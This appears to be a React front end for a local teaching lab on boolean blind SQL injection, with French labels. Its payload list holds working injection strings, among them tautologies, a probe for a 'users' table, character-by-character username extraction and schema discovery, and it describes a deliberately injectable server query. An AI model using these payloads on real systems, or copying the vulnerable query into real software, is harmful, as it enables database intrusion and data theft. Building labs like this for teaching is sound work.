import { useState, useRef } from "react";

const API = "http://localhost:5000";

const PAYLOADS = [
  { label: "Normal ID",       value: "1",
    desc: "Requête normale — retourne un résultat valide" },
  { label: "Always True",     value: "1 OR 1=1",
    desc: "Condition toujours vraie → retourne des enregistrements" },
  { label: "Always False",    value: "1 AND 1=2",
    desc: "Condition toujours fausse → aucun résultat" },
  { label: "Table Probe",     value: "1 AND (SELECT COUNT(*) FROM users)>0",
    desc: "Vérifie si la table 'users' existe dans la base" },
  { label: "Extract Char",    value: "1 AND SUBSTR((SELECT username FROM users LIMIT 1),1,1)='a'",
    desc: "Teste si le 1er caractère du username est 'a'" },
  { label: "Schema Discovery",value: "1 AND (SELECT COUNT(*) FROM sqlite_master WHERE type='table')>2",
    desc: "Compte le nombre de tables dans la base" },
];

export default function SearchLab() {
  const [input, setInput]     = useState("");
  const [result, setResult]   = useState(null);
  const [loading, setLoading] = useState(false);
  const [history, setHistory] = useState([]);
  const histRef               = useRef(null);

  const search = async (payload = input) => {
    if (!String(payload).trim()) return;
    setLoading(true);

    const t0 = performance.now();
    try {
      const res  = await fetch(`${API}/search_student`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        credentials: "include",
        body: JSON.stringify({ id: payload }),
      });
      const data   = await res.json();
      const elapsed = ((performance.now() - t0) / 1000).toFixed(3);
      const entry  = { id: Date.now(), payload, result: data.result, elapsed, found: data.result === "Found" };
      setResult(entry);
      setHistory(h => [entry, ...h].slice(0, 40));
    } catch {
      const elapsed = ((performance.now() - t0) / 1000).toFixed(3);
      setResult({ id: Date.now(), payload, result: "Connection Error", elapsed, found: false, error: true });
    } finally {
      setLoading(false);
    }
  };

  return (
    <>
      <style>{`
        @import url('https://fonts.googleapis.com/css2?family=DM+Mono:wght@400;500&family=Syne:wght@600;700;800&display=swap');

        .sl { min-height:100vh; background:#080c10;
          background-image:
            radial-gradient(ellipse 70% 40% at 50% 0%,rgba(30,58,138,.14) 0%,transparent 70%),
            radial-gradient(ellipse 40% 30% at 90% 90%,rgba(252,211,77,.04) 0%,transparent 60%);
          padding:36px 28px 60px; font-family:'Syne',sans-serif; color:#fff; }

        .sl::before { content:''; position:fixed; inset:0; z-index:0;
          background-image:linear-gradient(rgba(30,58,138,.05) 1px,transparent 1px),
            linear-gradient(90deg,rgba(30,58,138,.05) 1px,transparent 1px);
          background-size:48px 48px; pointer-events:none;
          mask-image:radial-gradient(ellipse 90% 90% at 50% 50%,black 20%,transparent 100%); }

        .sl-inner { position:relative; z-index:1; max-width:980px; margin:0 auto; }

        /* header */
        .sl-eyebrow { display:inline-flex; align-items:center; gap:6px;
          padding:4px 10px; border-radius:999px;
          background:rgba(252,211,77,.08); border:1px solid rgba(252,211,77,.18);
          font-family:'DM Mono',monospace; font-size:.62rem; letter-spacing:.14em;
          color:rgba(252,211,77,.65); text-transform:uppercase; margin-bottom:14px; }
        .sl-eyebrow::before { content:''; width:5px; height:5px; border-radius:50%;
          background:#fcd34d; box-shadow:0 0 8px #fcd34d;
          animation:slDot 2s ease-in-out infinite; }
        @keyframes slDot { 0%,100%{opacity:.6} 50%{opacity:1;box-shadow:0 0 14px #fcd34d} }

        .sl-title { font-size:2rem; font-weight:800; letter-spacing:-.03em; line-height:1.1;
          margin-bottom:8px;
          background:linear-gradient(135deg,#fff 40%,rgba(252,211,77,.6));
          -webkit-background-clip:text; -webkit-text-fill-color:transparent; }
        .sl-sub { font-family:'DM Mono',monospace; font-size:.73rem;
          color:rgba(255,255,255,.28); letter-spacing:.04em; margin-bottom:28px; }

        /* explainer */
        .sl-explain { background:rgba(252,211,77,.04); border:1px solid rgba(252,211,77,.1);
          border-radius:14px; padding:16px 20px; margin-bottom:28px;
          font-family:'DM Mono',monospace; font-size:.71rem; color:rgba(255,255,255,.38);
          line-height:1.8; }
        .sl-explain strong { color:rgba(252,211,77,.7); font-weight:500; }
        .sl-explain code { background:rgba(255,255,255,.06); border-radius:4px;
          padding:1px 6px; color:rgba(252,211,77,.55); font-size:.67rem; }

        /* layout */
        .sl-grid { display:grid; grid-template-columns:1fr 330px; gap:20px; align-items:start; }
        @media(max-width:820px){ .sl-grid{ grid-template-columns:1fr; } }

        /* panel */
        .sl-panel { background:linear-gradient(160deg,#0d1623 0%,#0a1020 60%,#080d18 100%);
          border:1px solid rgba(255,255,255,.06); border-radius:18px; overflow:hidden;
          box-shadow:0 8px 32px rgba(0,0,0,.45); }
        .sl-phead { padding:13px 20px; border-bottom:1px solid rgba(255,255,255,.05);
          display:flex; align-items:center; gap:9px;
          background:rgba(255,255,255,.02); }
        .sl-ptitle { font-size:.68rem; font-weight:700; letter-spacing:.14em;
          text-transform:uppercase; color:rgba(255,255,255,.3); }
        .sl-pdot { width:6px; height:6px; border-radius:50%;
          background:#fcd34d; box-shadow:0 0 8px #fcd34d;
          animation:slDot 2s ease-in-out infinite; }
        .sl-pdot.blue { background:#93c5fd; box-shadow:0 0 8px #93c5fd; animation:none; }

        /* search area */
        .sl-body { padding:20px; }
        .sl-row { display:flex; gap:10px; margin-bottom:16px; }

        .sl-iwrap { position:relative; flex:1; }
        .sl-iico { position:absolute; left:12px; top:50%; transform:translateY(-50%);
          width:15px; height:15px; color:rgba(255,255,255,.2); pointer-events:none; }
        .sl-input { width:100%; padding:11px 14px 11px 37px; border-radius:10px;
          background:rgba(255,255,255,.04); border:1px solid rgba(255,255,255,.08);
          color:#fff; font-family:'DM Mono',monospace; font-size:.84rem; outline:none;
          transition:border-color .2s,box-shadow .2s,background .2s; }
        .sl-input::placeholder { color:rgba(255,255,255,.2); }
        .sl-input:focus { background:rgba(252,211,77,.04);
          border-color:rgba(252,211,77,.35); box-shadow:0 0 0 3px rgba(252,211,77,.07); }

        .sl-btn { padding:11px 20px; border-radius:10px; border:none;
          cursor:pointer; font-family:'Syne',sans-serif; font-size:.8rem;
          font-weight:700; letter-spacing:.05em; text-transform:uppercase;
          color:#0a0e14; background:linear-gradient(135deg,#fbbf24,#fcd34d);
          box-shadow:0 4px 16px rgba(251,191,36,.3);
          transition:transform .18s,box-shadow .18s;
          display:flex; align-items:center; gap:6px; white-space:nowrap; }
        .sl-btn:hover:not(:disabled) { transform:translateY(-2px); box-shadow:0 8px 24px rgba(251,191,36,.45); }
        .sl-btn:disabled { opacity:.5; cursor:not-allowed; }

        /* result */
        .sl-res { border-radius:10px; padding:14px 16px;
          border:1px solid transparent; font-family:'DM Mono',monospace;
          font-size:.77rem; display:flex; align-items:center; gap:12px;
          animation:slUp .25s cubic-bezier(.22,1,.36,1) both; }
        @keyframes slUp { from{opacity:0;transform:translateY(8px)} to{opacity:1;transform:none} }
        .sl-res.found    { background:rgba(34,197,94,.07);  border-color:rgba(34,197,94,.2); }
        .sl-res.notfound { background:rgba(248,113,113,.07); border-color:rgba(248,113,113,.2); }
        .sl-res.err      { background:rgba(251,191,36,.07); border-color:rgba(251,191,36,.2); }
        .sl-res-ico { font-size:20px; flex-shrink:0; }
        .sl-res-status { font-weight:500; font-size:.84rem; margin-bottom:3px; }
        .sl-res.found    .sl-res-status { color:#4ade80; }
        .sl-res.notfound .sl-res-status { color:#f87171; }
        .sl-res.err      .sl-res-status { color:#fbbf24; }
        .sl-res-meta { color:rgba(255,255,255,.28); font-size:.66rem; }

        /* sql display */
        .sl-sql { margin-top:13px; padding:12px 15px;
          background:rgba(0,0,0,.3); border-radius:8px;
          border:1px solid rgba(255,255,255,.05);
          font-family:'DM Mono',monospace; font-size:.69rem;
          color:rgba(255,255,255,.28); line-height:1.65;
          animation:slUp .3s cubic-bezier(.22,1,.36,1) both; }
        .sl-sql-lbl { font-size:.58rem; letter-spacing:.12em; text-transform:uppercase;
          color:rgba(255,255,255,.18); margin-bottom:6px; }
        .sl-sql-normal { color:rgba(147,197,253,.45); }
        .sl-sql-inject { color:#f87171; }
        .sl-sql-verdict { margin-top:6px; font-size:.64rem; }

        /* payloads */
        .sl-plist { padding:12px; display:flex; flex-direction:column; gap:6px; }
        .sl-pbtn { width:100%; text-align:left; background:rgba(255,255,255,.03);
          border:1px solid rgba(255,255,255,.06); border-radius:9px;
          padding:10px 13px; cursor:pointer;
          transition:background .18s,border-color .18s,transform .15s;
          display:flex; flex-direction:column; gap:3px; }
        .sl-pbtn:hover { background:rgba(252,211,77,.07);
          border-color:rgba(252,211,77,.2); transform:translateX(3px); }
        .sl-pbtn:disabled { opacity:.4; cursor:not-allowed; transform:none; }
        .sl-plabel { font-family:'Syne',sans-serif; font-size:.7rem;
          font-weight:700; color:rgba(255,255,255,.7); }
        .sl-pval { font-family:'DM Mono',monospace; font-size:.63rem;
          color:rgba(252,211,77,.5); }
        .sl-pdesc { font-family:'DM Mono',monospace; font-size:.6rem;
          color:rgba(255,255,255,.2); margin-top:1px; }

        /* history */
        .sl-hist { margin-top:20px; }
        .sl-hist-head { display:flex; align-items:center; justify-content:space-between; margin-bottom:10px; }
        .sl-hist-title { font-size:.68rem; font-weight:700; letter-spacing:.12em;
          text-transform:uppercase; color:rgba(255,255,255,.22); }
        .sl-hist-clear { font-family:'DM Mono',monospace; font-size:.6rem;
          color:rgba(248,113,113,.45); background:none; border:none; cursor:pointer;
          padding:2px 6px; border-radius:4px;
          transition:color .18s,background .18s; }
        .sl-hist-clear:hover { color:#f87171; background:rgba(248,113,113,.08); }
        .sl-hist-list { max-height:230px; overflow-y:auto;
          display:flex; flex-direction:column; gap:5px;
          scrollbar-width:thin; scrollbar-color:rgba(255,255,255,.08) transparent; }
        .sl-hist-item { display:flex; align-items:center; gap:9px;
          padding:8px 12px; border-radius:8px;
          background:rgba(255,255,255,.02); border:1px solid rgba(255,255,255,.04);
          cursor:pointer; transition:background .15s; }
        .sl-hist-item:hover { background:rgba(255,255,255,.05); }
        .sl-hdot { width:6px; height:6px; border-radius:50%; flex-shrink:0; }
        .sl-hdot.f  { background:#4ade80; box-shadow:0 0 6px #4ade80; }
        .sl-hdot.nf { background:#f87171; box-shadow:0 0 6px #f87171; }
        .sl-hpay { font-family:'DM Mono',monospace; font-size:.66rem;
          color:rgba(255,255,255,.4); flex:1;
          overflow:hidden; text-overflow:ellipsis; white-space:nowrap; }
        .sl-hbadge { font-family:'DM Mono',monospace; font-size:.58rem;
          padding:2px 7px; border-radius:999px; flex-shrink:0; }
        .sl-hbadge.f  { background:rgba(34,197,94,.1);   color:#4ade80; }
        .sl-hbadge.nf { background:rgba(248,113,113,.1); color:#f87171; }
        .sl-htime { font-family:'DM Mono',monospace; font-size:.58rem;
          color:rgba(255,255,255,.18); flex-shrink:0; }

        @keyframes spin { to{transform:rotate(360deg)} }
        .sl-spin { width:13px; height:13px; border:2px solid rgba(10,14,20,.3);
          border-top-color:#0a0e14; border-radius:50%;
          animation:spin .7s linear infinite; }
      `}</style>

      <div className="sl">
        <div className="sl-inner">

          {/* Header */}
          <div className="sl-eyebrow">Boolean Blind SQLi Lab</div>
          <div className="sl-title">Blind SQL Injection</div>
          <div className="sl-sub">// aucune donnée retournée — seul True / False révèle la base</div>

          {/* Explainer */}
          <div className="sl-explain">
            <strong>Principe :</strong> L'application ne retourne jamais de données directement.
            L'attaquant injecte des conditions booléennes (<code>AND 1=1</code> vs <code>AND 1=2</code>)
            et déduit des informations selon que la réponse est <strong>Found</strong> ou <strong>Not Found</strong>.
            {" "}Requête vulnérable côté serveur :{" "}
            <code>SELECT * FROM students WHERE id=<strong style={{color:"#f87171"}}>[input]</strong></code>
          </div>

          <div className="sl-grid">

            {/* Left — input + result + history */}
            <div>
              <div className="sl-panel">
                <div className="sl-phead">
                  <div className="sl-pdot" />
                  <span className="sl-ptitle">Injection Point</span>
                </div>
                <div className="sl-body">

                  <div className="sl-row">
                    <div className="sl-iwrap">
                      <svg className="sl-iico" viewBox="0 0 24 24" fill="none" stroke="currentColor" strokeWidth="1.8" strokeLinecap="round" strokeLinejoin="round">
                        <circle cx="11" cy="11" r="8"/><path d="M21 21l-4.35-4.35"/>
                      </svg>
                      <input
                        className="sl-input"
                        placeholder="1  ·  1 OR 1=1  ·  1 AND 1=2"
                        value={input}
                        onChange={e => setInput(e.target.value)}
                        onKeyDown={e => e.key === "Enter" && search()}
                        spellCheck={false}
                        autoComplete="off"
                      />
                    </div>
                    <button className="sl-btn" onClick={() => search()} disabled={loading}>
                      {loading
                        ? <><div className="sl-spin"/> Testing…</>
                        : <>
                            <svg width="13" height="13" viewBox="0 0 24 24" fill="none" stroke="currentColor" strokeWidth="2.2" strokeLinecap="round" strokeLinejoin="round">
                              <polyline points="13 2 3 14 12 14 11 22 21 10 12 10 13 2"/>
                            </svg>
                            Inject
                          </>
                      }
                    </button>
                  </div>

                  {/* Result */}
                  {result && (
                    <div className={`sl-res ${result.error ? "err" : result.found ? "found" : "notfound"}`}>
                      <span className="sl-res-ico">
                        {result.error ? "⚠️" : result.found ? "✅" : "❌"}
                      </span>
                      <div>
                        <div className="sl-res-status">
                          {result.error ? "Connection Error" : result.result}
                        </div>
                        <div className="sl-res-meta">
                          payload: <code style={{color:"rgba(252,211,77,.5)"}}>{result.payload}</code>
                          {" · "}{result.elapsed}s
                        </div>
                      </div>
                    </div>
                  )}

                  {/* SQL reconstruction */}
                  {result && !result.error && (
                    <div className="sl-sql">
                      <div className="sl-sql-lbl">Requête SQL exécutée côté serveur</div>
                      <div>
                        <span className="sl-sql-normal">SELECT * FROM students WHERE id=</span>
                        <span className="sl-sql-inject">{result.payload}</span>
                      </div>
                      <div className="sl-sql-verdict" style={{color: result.found ? "rgba(74,222,128,.55)" : "rgba(248,113,113,.55)"}}>
                        → {result.found
                          ? "Condition vraie — enregistrement retourné (Found)"
                          : "Condition fausse — aucun enregistrement (Not Found)"}
                      </div>
                    </div>
                  )}
                </div>
              </div>

              {/* History */}
              {history.length > 0 && (
                <div className="sl-hist">
                  <div className="sl-hist-head">
                    <span className="sl-hist-title">Historique ({history.length})</span>
                    <button className="sl-hist-clear" onClick={() => setHistory([])}>effacer</button>
                  </div>
                  <div className="sl-hist-list" ref={histRef}>
                    {history.map(h => (
                      <div key={h.id} className="sl-hist-item" onClick={() => setInput(h.payload)} title="Réutiliser ce payload">
                        <div className={`sl-hdot ${h.found ? "f" : "nf"}`} />
                        <span className="sl-hpay">{h.payload}</span>
                        <span className={`sl-hbadge ${h.found ? "f" : "nf"}`}>{h.result}</span>
                        <span className="sl-htime">{h.elapsed}s</span>
                      </div>
                    ))}
                  </div>
                </div>
              )}
            </div>

            {/* Right — payloads */}
            <div className="sl-panel">
              <div className="sl-phead">
                <div className="sl-pdot blue" />
                <span className="sl-ptitle">Payloads de démonstration</span>
              </div>
              <div className="sl-plist">
                {PAYLOADS.map(p => (
                  <button
                    key={p.label}
                    className="sl-pbtn"
                    onClick={() => { setInput(p.value); search(p.value); }}
                    disabled={loading}
                  >
                    <span className="sl-plabel">{p.label}</span>
                    <span className="sl-pval">{p.value}</span>
                    <span className="sl-pdesc">{p.desc}</span>
                  </button>
                ))}
              </div>
            </div>

          </div>
        </div>
      </div>
    </>
  );
}
